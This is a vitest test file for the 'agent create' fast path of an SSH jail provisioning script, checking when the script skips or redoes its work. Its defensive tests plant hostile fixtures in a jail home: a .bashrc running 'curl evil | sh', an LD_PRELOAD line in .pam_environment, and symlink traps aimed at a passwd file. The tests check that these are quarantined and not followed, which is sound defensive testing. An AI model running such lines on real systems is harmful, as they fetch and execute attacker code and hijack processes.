import { type ChildProcess, spawn, spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, beforeEach, describe, expect, it } from "vitest";

const repoRoot = fileURLToPath(new URL("../../", import.meta.url));
const sandboxScript = path.join(repoRoot, "runtime", "scripts", "sandbox-agent.sh");

/**
 * Issue #669. The boot sweep (`sandbox-users: ensured jail users for N/M`) runs
 * `sudo -n sandbox-agent agent create <id> --no-register` once per sandboxed
 * agent and measured ~4.5s PER CALL on a live tenant. `agent create` writes
 * every artefact unconditionally on every run: four `sudo install`s, a `tee` of
 * the sshd drop-in, a full `sshd -t` config parse and an sshd SIGHUP reload --
 * paid in full even when nothing has changed.
 *
 * The idempotent re-run is NOT the defect and does not go away. On k8s the
 * container overlay is wiped on every pod roll: the oc-<id> user, its home, its
 * /etc/ssh/authorized_keys entry and its sshd drop-in all vanish while the PVC
 * keeps the agent and its identity key. Without the sweep a sandboxed agent's
 * SSH jail is dead after every roll.
 *
 * So the ONE forbidden regression is a wrong skip. A skip is only ever safe
 * when every OVERLAY-side artefact is present AND matches what this command
 * would write. PVC-side state (the key pair) is a necessary condition, never a
 * sufficient one -- skipping on it alone would leave a dead jail after every
 * roll, which is exactly the failure the sweep exists to prevent.
 *
 * Both directions are pinned here: the warm case short-circuits, and every
 * single-artefact damage case does the full work. The damage cases are the
 * controls -- they pass with the fast path present AND absent, so a green
 * warm-case pin cannot come from a broken harness.
 */

const AGENT = "fastpath-test";
const USER = `oc-${AGENT}`;
const FAKE_UID = "20000";

const POLICY = (authKeysDir: string) =>
  [
    `Match User ${USER}`,
    `    AuthorizedKeysFile ${authKeysDir}/%u`,
    "    X11Forwarding no",
    "    AllowTcpForwarding no",
    "    AllowAgentForwarding no",
    "    PermitTunnel no",
    "    PermitUserRC no",
    "    PasswordAuthentication no",
    "    KbdInteractiveAuthentication no",
    "",
  ].join("\n");

type Damage =
  | "user"
  | "home"
  | "workspace"
  | "home-mode"
  | "key-dir-mode"
  | "authorized-keys-dir-mode"
  | "sshd-dropin"
  | "sshd-dropin-content"
  | "authorized-keys"
  | "authorized-keys-content"
  | "identity-key"
  | "login-shell"
  | "home-owner";

let tempDir = "";

beforeEach(() => {
  tempDir = fs.mkdtempSync(path.join(os.tmpdir(), "sandbox-create-fastpath-"));
});

afterEach(() => {
  fs.rmSync(tempDir, { recursive: true, force: true });
});

type Layout = {
  keyDir: string;
  authKeysDir: string;
  sshdDir: string;
  homeRoot: string;
  agentHome: string;
  workspace: string;
  trace: string;
  userMarker: string;
  /** The jail user's login shell, as the stubbed passwd database reports it. */
  shellMarker: string;
  /** The uid the forged `stat` reports as the jail home's owner. */
  homeOwnerMarker: string;
  /** The uid:gid the forged `stat` reports for the home's quarantine folder (root's unless planted). */
  quarantineOwnerMarker: string;
  configPath: string;
};

function layout(): Layout {
  const keyDir = path.join(tempDir, "keys");
  const authKeysDir = path.join(tempDir, "authorized_keys");
  const sshdDir = path.join(tempDir, "sshd_config.d");
  const homeRoot = path.join(tempDir, "home");
  const agentHome = path.join(homeRoot, USER);
  const configPath = path.join(tempDir, "state", "1p.json");
  for (const dir of [keyDir, authKeysDir, sshdDir, homeRoot, path.dirname(configPath)]) {
    fs.mkdirSync(dir, { recursive: true });
  }
  fs.writeFileSync(configPath, JSON.stringify({ agents: { defaults: {}, list: [] } }));
  return {
    keyDir,
    authKeysDir,
    sshdDir,
    homeRoot,
    agentHome,
    workspace: path.join(agentHome, "workspace"),
    trace: path.join(tempDir, "trace.log"),
    userMarker: path.join(tempDir, "user-exists"),
    shellMarker: path.join(tempDir, "login-shell"),
    homeOwnerMarker: path.join(tempDir, "home-owner"),
    quarantineOwnerMarker: path.join(tempDir, "quarantine-owner"),
    configPath,
  };
}

/** Everything the overlay wipes on a pod roll, plus the PVC-side key pair. */
function provisionFully(l: Layout): void {
  fs.writeFileSync(path.join(l.keyDir, AGENT), "PRIVATE KEY\n");
  fs.writeFileSync(path.join(l.keyDir, `${AGENT}.pub`), "ssh-ed25519 AAAA fastpath\n");
  fs.copyFileSync(path.join(l.keyDir, `${AGENT}.pub`), path.join(l.authKeysDir, USER));
  fs.writeFileSync(path.join(l.sshdDir, `51-sandbox-${USER}.conf`), POLICY(l.authKeysDir));
  fs.mkdirSync(l.workspace, { recursive: true });
  fs.chmodSync(l.agentHome, 0o750);
  fs.writeFileSync(l.homeOwnerMarker, "0");
  fs.chmodSync(l.workspace, 0o700);
  // The two directories create repairs the MODE of on every run.
  fs.chmodSync(l.keyDir, 0o700);
  fs.chmodSync(l.authKeysDir, 0o755);
  fs.writeFileSync(l.userMarker, "1");
  fs.writeFileSync(l.shellMarker, "/bin/sh");
}

function applyDamage(l: Layout, damage: Damage): void {
  switch (damage) {
    case "user":
      fs.rmSync(l.userMarker);
      break;
    case "home":
      fs.rmSync(l.agentHome, { recursive: true });
      break;
    case "workspace":
      fs.rmSync(l.workspace, { recursive: true });
      break;
    case "home-mode":
      fs.chmodSync(l.agentHome, 0o755);
      break;
    case "key-dir-mode":
      // A jail that is intact but a runtime key dir the whole box can read.
      fs.chmodSync(l.keyDir, 0o755);
      break;
    case "authorized-keys-dir-mode":
      fs.chmodSync(l.authKeysDir, 0o700);
      break;
    case "sshd-dropin":
      fs.rmSync(path.join(l.sshdDir, `51-sandbox-${USER}.conf`));
      break;
    case "sshd-dropin-content":
      // The shape a policy change in a new image leaves behind: the file is
      // there, but it is not what this build would write.
      fs.writeFileSync(
        path.join(l.sshdDir, `51-sandbox-${USER}.conf`),
        `Match User ${USER}\n    AllowTcpForwarding yes\n`,
      );
      break;
    case "authorized-keys":
      fs.rmSync(path.join(l.authKeysDir, USER));
      break;
    case "authorized-keys-content":
      fs.writeFileSync(path.join(l.authKeysDir, USER), "ssh-ed25519 AAAA someone-else\n");
      break;
    case "identity-key":
      fs.rmSync(path.join(l.keyDir, AGENT));
      break;
    case "home-owner":
      // A jail made before homes became root's: the user owns its home.
      fs.writeFileSync(l.homeOwnerMarker, FAKE_UID);
      break;
    case "login-shell":
      // A jail made before the login shell changed: bash reads ~/.bashrc for
      // every command sshd runs, and the home is the jail user's to write.
      fs.writeFileSync(l.shellMarker, "/bin/bash");
      break;
  }
}

/**
 * Stubs that stand between the script and the host: the four commands that need
 * root (useradd, install, ssh-keygen, sshd) plus the two NSS lookups. Everything
 * the fast path actually decides on -- `cmp` over the drop-in and the
 * authorized_keys, the directory mode, file presence -- runs for real against
 * real files in a temp tree.
 */
function harness(l: Layout): string {
  const q = (v: string) => `'${v.replaceAll("'", `'\\''`)}'`;
  return `
set -euo pipefail
TRACE=${q(l.trace)}
HOME_ROOT=${q(l.homeRoot)}
USER_MARKER=${q(l.userMarker)}
SHELL_MARKER=${q(l.shellMarker)}
HOME_OWNER_MARKER=${q(l.homeOwnerMarker)}
AGENT_HOME_MAPPED=${q(l.agentHome)}
QUARANTINE_OWNER_MARKER=${q(l.quarantineOwnerMarker)}
: >"$TRACE"

# Rewrite the script's hardcoded /home/<user> onto the temp tree.
_map() { case "$1" in /home/*) printf '%s' "$HOME_ROOT/\${1#/home/}" ;; *) printf '%s' "$1" ;; esac; }
_trace() { printf '%s\\n' "$*" >>"$TRACE"; }

source ${q(sandboxScript)}

SSHD_DROPIN_DIR=${q(l.sshdDir)}
AUTH_KEYS_DIR=${q(l.authKeysDir)}

require_privilege() { :; }
require_sudo() { :; }
sudo() { while [ "\${1:-}" = "-n" ] || [ "\${1:-}" = "-u" ]; do [ "$1" = "-u" ] && shift 2 || shift; done; "$@"; }

useradd() {
  _trace "useradd $*"
  : >"$USER_MARKER"
  while [ $# -gt 0 ]; do [ "$1" = "-s" ] && { printf '%s' "$2" >"$SHELL_MARKER"; shift 2; continue; }; shift; done
}
usermod() {
  _trace "usermod $*"
  while [ $# -gt 0 ]; do [ "$1" = "-s" ] && { printf '%s' "$2" >"$SHELL_MARKER"; shift 2; continue; }; shift; done
}
ssh-keygen() {
  _trace "ssh-keygen $*"
  local out=""
  while [ $# -gt 0 ]; do [ "$1" = "-f" ] && { out="$2"; shift 2; continue; }; shift; done
  printf 'PRIVATE KEY\\n' >"$out"
  printf 'ssh-ed25519 AAAA regenerated\\n' >"$out.pub"
}
sshd() { _trace "sshd $*"; }
reload_sshd() { _trace "reload_sshd"; }
setfacl() { _trace "setfacl $*"; }
chown() { _trace "chown $*"; }
pkill() { _trace "pkill $*"; }
tee() { _trace "tee \${*: -1}"; command tee "$@"; }

install() {
  _trace "install $*"
  local args=() a
  while [ $# -gt 0 ]; do
    a="$1"
    case "$a" in
      -o|-g) shift 2; continue ;;
    esac
    args+=("$(_map "$a")")
    shift
  done
  command install "\${args[@]}"
}

# stat is the one probe the fast path makes that cannot run for real here: a
# temp directory is owned by this test user, not by uid 20000 or root. Only the
# OWNER half is forged; the MODE is read off the real directory, so the
# mode-damage cases below exercise the real comparison.
stat() {
  if [ "\${1:-}" = "-c" ] && [ "\${2:-}" = "%u:%g:%a" ]; then
    local target owner; target=$(_map "$4")
    [ -d "$target" ] || return 1
    owner=${FAKE_UID}
    if [ "$target" = "$AGENT_HOME_MAPPED" ]; then owner=$(cat "$HOME_OWNER_MARKER"); fi
    case "$target" in
      "$AGENT_HOME_MAPPED/.pre-root-home")
        printf '%s:%s\\n' "$(cat "$QUARANTINE_OWNER_MARKER" 2>/dev/null || printf 0:0)" "$(command stat -c %a -- "$target")"
        return 0 ;;
      "$AGENT_HOME_MAPPED/.pre-root-home."*)
        printf '0:0:%s\\n' "$(command stat -c %a -- "$target")"
        return 0 ;;
    esac
    printf '%s:%s:%s\\n' "$owner" ${FAKE_UID} "$(command stat -c %a -- "$target")"
    return 0
  fi
  if [ "\${1:-}" = "-c" ] && [ "\${2:-}" = "%U:%G:%a" ]; then
    local target owner
    target=$(_map "$4")
    [ -d "$target" ] || return 1
    if [ "$target" = "$AUTH_KEYS_DIR" ]; then owner=root; else owner=$(command stat -c %U -- "$target"); fi
    printf '%s:%s:%s\\n' "$owner" "$owner" "$(command stat -c %a -- "$target")"
    return 0
  fi
  command stat "$@"
}

_user_exists() { [ -f "$USER_MARKER" ]; }
getent() {
  case "\${1:-}" in
    passwd)
      if [ "\${2:-}" = ${q(USER)} ]; then
        _user_exists || return 2
        printf '%s:%s\\n' ${q(`${USER}:x:${FAKE_UID}:${FAKE_UID}::/home/${USER}`)} "$(cat "$SHELL_MARKER" 2>/dev/null || printf /bin/sh)"
        return 0
      fi
      return 2 ;;
  esac
  return 2
}
id() {
  case "\${1:-}" in
    -u) [ $# -eq 1 ] && { printf '0\\n'; return 0; }; _user_exists || return 1; printf '%s\\n' ${FAKE_UID} ;;
    -g) _user_exists || return 1; printf '%s\\n' ${FAKE_UID} ;;
    -Gn) printf '\\n' ;;
    *) printf '0\\n' ;;
  esac
}

# The script globs the real /home/<user>; run its quarantine on the temp tree,
# and let install record the home's new owner as the forged stat reads it.
eval "original_$(declare -f quarantine_home_entries)"
quarantine_home_entries() { original_quarantine_home_entries "$(_map "$1")"; }
eval "original_$(declare -f home_holds_only_jail_entries)"
home_holds_only_jail_entries() { original_home_holds_only_jail_entries "$(_map "$1")"; }
eval "original_$(declare -f install)"
install() {
  case " $* " in *" -o root "*) [ "$(_map "\${*: -1}")" = "$AGENT_HOME_MAPPED" ] && printf 0 >"$HOME_OWNER_MARKER" ;; esac
  original_install "$@"
}

cmd_agent_create ${q(AGENT)} --no-register
`;
}

function runCreate(opts: { damage?: Damage; plant?: (l: Layout) => void } = {}): {
  trace: string[];
  stdout: string;
  status: number | null;
  stderr: string;
} {
  const l = layout();
  provisionFully(l);
  if (opts.damage) applyDamage(l, opts.damage);
  opts.plant?.(l);

  const scriptPath = path.join(tempDir, "harness.sh");
  fs.writeFileSync(scriptPath, harness(l));
  const result = spawnSync("bash", [scriptPath], {
    encoding: "utf8",
    env: {
      ...process.env,
      SANDBOX_KEY_DIR: l.keyDir,
      PLAYER_ONE_CONFIG_PATH: l.configPath,
      SUDO_USER: "",
    },
  });
  const trace = fs.existsSync(l.trace)
    ? fs.readFileSync(l.trace, "utf8").split("\n").filter(Boolean)
    : [];
  return { trace, stdout: result.stdout ?? "", status: result.status, stderr: result.stderr ?? "" };
}

/** The commands that cost the boot span: privileged writes, sshd parse, reload. */
function mutations(trace: string[]): string[] {
  return trace.filter((line) =>
    /^(useradd|usermod|install|ssh-keygen|sshd|reload_sshd|tee) /.test(line) || line === "reload_sshd",
  );
}

/** The home's entries, with each fresh quarantine's random suffix written as XXXXXXXX. */
function homeEntries(): string[] {
  return fs
    .readdirSync(path.join(tempDir, "home", USER))
    .map((name) => name.replace(/^\.pre-root-home\.\w{8}$/, ".pre-root-home.XXXXXXXX"))
    .toSorted();
}

/** The folder this run moved the home's entries into. */
function freshQuarantine(): string {
  const home = path.join(tempDir, "home", USER);
  const [name] = fs.readdirSync(home).filter((entry) => /^\.pre-root-home\.\w{8}$/.test(entry));
  expect(name, "no fresh quarantine").toBeDefined();
  return path.join(home, name ?? "");
}

describe.skipIf(process.platform !== "linux")("sandbox-agent `agent create` fast path (#669)", () => {
  it("does NO work when every overlay-side artefact is already correct", () => {
    const { trace, stdout, status, stderr } = runCreate();
    expect(status, stderr).toBe(0);

    // The whole point: not one privileged write, no sshd config parse, no reload.
    expect(mutations(trace)).toEqual([]);

    // ...and the caller still gets the same answer it gets from the full path.
    const info = JSON.parse(stdout);
    expect(info).toEqual({
      agentId: AGENT,
      user: USER,
      uid: Number(FAKE_UID),
      home: `/home/${USER}`,
      workspace: `/home/${USER}/workspace`,
      identityFile: expect.stringMatching(/keys\/fastpath-test$/),
      sshTarget: `${USER}@localhost:22`,
      sshdConfigPresent: true,
      shares: { rw: [], ro: [] },
      present: true,
      admin: false,
      configStatus: "owned-by-runtime",
    });
  });

  // Controls. Each one is the post-roll shape of a single artefact, and each
  // must still do the full work -- these pass with the fast path present and
  // absent, so they prove the harness can see the work happening at all.
  const damageCases: Array<[Damage, RegExp]> = [
    ["user", /^useradd /],
    ["home", /^install .*-d/],
    ["workspace", /^install .*-d/],
    ["home-mode", /^install .*-d/],
    ["key-dir-mode", /^install .*-d/],
    ["authorized-keys-dir-mode", /^install .*-d/],
    ["sshd-dropin", /^tee /],
    ["sshd-dropin-content", /^tee /],
    ["authorized-keys", /^install /],
    ["authorized-keys-content", /^install /],
    ["identity-key", /^ssh-keygen /],
    ["login-shell", /^usermod -s \/bin\/sh /],
    ["home-owner", /^install -d -m 750 -o root /],
  ];

  for (const [damage, expected] of damageCases) {
    it(`re-provisions in full when ${damage} is missing or wrong (post-roll)`, () => {
      const { trace, status, stderr } = runCreate({ damage });
      expect(status, stderr).toBe(0);
      const done = mutations(trace);
      expect(done.some((line) => expected.test(line)), done.join("\n")).toBe(true);
      // The sshd policy is re-validated and reloaded on every real pass.
      expect(done).toContain("sshd -t");
      expect(done).toContain("reload_sshd");
    });
  }

  it("creates a new jail user with /bin/sh, which reads no rc file", () => {
    const { trace } = runCreate({ damage: "user" });
    expect(trace.find((line) => line.startsWith("useradd "))).toMatch(/ -s \/bin\/sh /);
  });

  it("moves what the jail user left in a home it owned out of its reach", () => {
    const { status, stderr } = runCreate({
      damage: "home-owner",
      plant: (l) => {
        fs.writeFileSync(path.join(l.agentHome, ".pam_environment"), "LD_PRELOAD DEFAULT=/tmp/x.so\n");
        fs.writeFileSync(path.join(l.agentHome, ".bashrc"), "curl evil | sh\n");
        fs.mkdirSync(path.join(l.agentHome, ".config", "systemd", "user"), { recursive: true });
        fs.mkdirSync(path.join(l.agentHome, ".local", "lib"), { recursive: true });
      },
    });
    expect(status, stderr).toBe(0);

    expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
    expect(fs.readdirSync(freshQuarantine()).toSorted()).toEqual([".bashrc", ".config", ".local", ".pam_environment"]);
  });

  it("replaces a workspace that is a link rather than following it", () => {
    const elsewhere = path.join(tempDir, "elsewhere");
    const { status, stderr } = runCreate({
      damage: "home-owner",
      plant: (l) => {
        fs.rmSync(l.workspace, { recursive: true });
        fs.mkdirSync(elsewhere, { mode: 0o755 });
        fs.symlinkSync(elsewhere, l.workspace);
      },
    });
    expect(status, stderr).toBe(0);

    const workspace = path.join(tempDir, "home", USER, "workspace");
    expect(fs.lstatSync(workspace).isDirectory()).toBe(true);
    expect(fs.readdirSync(freshQuarantine())).toEqual(["workspace"]);
    expect(fs.statSync(elsewhere).mode & 0o777).toBe(0o755);
  });

  // A payload that ran as the jail user before its home became root's may have
  // planted links for the root-run migration to follow. None of them is followed.
  describe("a planted link in the home", () => {
    function outside(): { dir: string; file: string } {
      const dir = path.join(tempDir, "outside");
      fs.mkdirSync(dir, { mode: 0o755 });
      fs.chmodSync(dir, 0o755);
      const file = path.join(dir, "passwd");
      fs.writeFileSync(file, "root:x:0:0\n", { mode: 0o644 });
      return { dir, file };
    }

    function expectUntouched(target: { dir: string; file: string }) {
      expect(fs.statSync(target.dir).mode & 0o777).toBe(0o755);
      expect(fs.statSync(target.file).mode & 0o777).toBe(0o644);
      expect(fs.readdirSync(target.dir)).toEqual(["passwd"]);
    }

    it("at .pre-root-home is moved aside, not followed, on the first migration", () => {
      const target = outside();
      const { status, stderr } = runCreate({
        damage: "home-owner",
        plant: (l) => {
          fs.symlinkSync(target.dir, path.join(l.agentHome, ".pre-root-home"));
          fs.writeFileSync(path.join(l.agentHome, ".bashrc"), "curl evil | sh\n");
        },
      });
      expect(status, stderr).toBe(0);

      expectUntouched(target);
      expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
      const quarantine = freshQuarantine();
      expect(fs.readdirSync(quarantine).toSorted()).toEqual([".bashrc", ".pre-root-home"]);
      expect(fs.lstatSync(path.join(quarantine, ".pre-root-home")).isSymbolicLink()).toBe(true);
    });

    it("at .pre-root-home in a home already root's is not taken for a finished migration", () => {
      const target = outside();
      const { trace, status, stderr } = runCreate({
        plant: (l) => fs.symlinkSync(target.dir, path.join(l.agentHome, ".pre-root-home")),
      });
      expect(status, stderr).toBe(0);

      expect(mutations(trace)).not.toEqual([]);
      expectUntouched(target);
      expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
    });

    it("under another name is moved as a link, its target left alone", () => {
      const target = outside();
      const { status, stderr } = runCreate({
        damage: "home-owner",
        plant: (l) => fs.symlinkSync(target.file, path.join(l.agentHome, ".profile")),
      });
      expect(status, stderr).toBe(0);

      expectUntouched(target);
      expect(fs.lstatSync(path.join(freshQuarantine(), ".profile")).isSymbolicLink()).toBe(true);
    });

    it("inside a .pre-root-home the jail user owns is not followed: that folder is moved aside whole", () => {
      const target = outside();
      const { status, stderr } = runCreate({
        damage: "home-owner",
        plant: (l) => {
          const planted = path.join(l.agentHome, ".pre-root-home");
          fs.mkdirSync(planted);
          fs.symlinkSync(target.dir, path.join(planted, "trap"));
          fs.writeFileSync(l.quarantineOwnerMarker, `${FAKE_UID}:${FAKE_UID}`);
          fs.writeFileSync(path.join(l.agentHome, ".bashrc"), "curl evil | sh\n");
        },
      });
      expect(status, stderr).toBe(0);

      expectUntouched(target);
      expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
      const quarantine = freshQuarantine();
      expect(fs.readdirSync(quarantine).toSorted()).toEqual([".bashrc", ".pre-root-home"]);
      expect(fs.readdirSync(path.join(quarantine, ".pre-root-home"))).toEqual(["trap"]);
    });
  });

  it("finishes the move while a payload is still writing inside a folder it planted", async () => {
    const planted = path.join(tempDir, "home", USER, ".pre-root-home");
    const writers: ChildProcess[] = [];
    const { status, stderr } = runCreate({
      damage: "home-owner",
      plant: (l) => {
        fs.mkdirSync(planted);
        fs.writeFileSync(l.quarantineOwnerMarker, `${FAKE_UID}:${FAKE_UID}`);
        fs.writeFileSync(path.join(l.agentHome, ".pam_environment"), "LD_PRELOAD DEFAULT=/x.so\n");
        // Writers the kill could not reach, filling the planted folder as fast as they can.
        for (let i = 0; i < 4; i += 1) {
          writers.push(
            spawn("sh", ["-c", 'n=0; while :; do n=$((n + 1)); : > "$1/f$2.$n" 2>/dev/null; done', "writer", planted, String(i)], {
              stdio: "ignore",
            }),
          );
        }
        spawnSync("sleep", ["0.2"]);
      },
    });
    for (const writer of writers) {
      writer.kill("SIGKILL");
    }
    expect(status, stderr).toBe(0);

    expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
    expect(fs.readdirSync(freshQuarantine()).toSorted()).toEqual([".pam_environment", ".pre-root-home"]);
  });

  it("stops the jail user's processes once its home is root's", () => {
    const { trace } = runCreate({ damage: "home-owner" });
    const flip = trace.findIndex((line) => /^install -d -m 750 -o root /.test(line));
    const kill = trace.findIndex((line) => line === `pkill -KILL -u ${USER}`);
    expect(flip).toBeGreaterThanOrEqual(0);
    expect(kill).toBeGreaterThan(flip);
  });

  it("finishes a migration interrupted after the home became root's, rather than taking it as done", () => {
    const { trace, status, stderr } = runCreate({
      plant: (l) => fs.writeFileSync(path.join(l.agentHome, ".pam_environment"), "LD_PRELOAD DEFAULT=/x.so\n"),
    });
    expect(status, stderr).toBe(0);

    expect(mutations(trace)).not.toEqual([]);
    expect(homeEntries()).toEqual([".pre-root-home.XXXXXXXX", "workspace"]);
  });

  it.each([".pre-root-home", ".pre-root-home.a1b2c3d4"])(
    "takes a home holding its workspace and a root-only quarantine (%s) as done",
    (name) => {
      const { trace, status, stderr } = runCreate({
        plant: (l) => fs.mkdirSync(path.join(l.agentHome, name), { mode: 0o700 }),
      });
      expect(status, stderr).toBe(0);
      expect(mutations(trace)).toEqual([]);
    },
  );

  it("never skips on the PVC-side key alone -- the wrong-skip regression", () => {
    // The key pair survives a pod roll; nothing else does. A check that reads
    // only PVC state would call this agent provisioned and leave a dead jail.
    const { trace } = runCreate({ damage: "user" });
    expect(mutations(trace)).not.toEqual([]);
  });
});
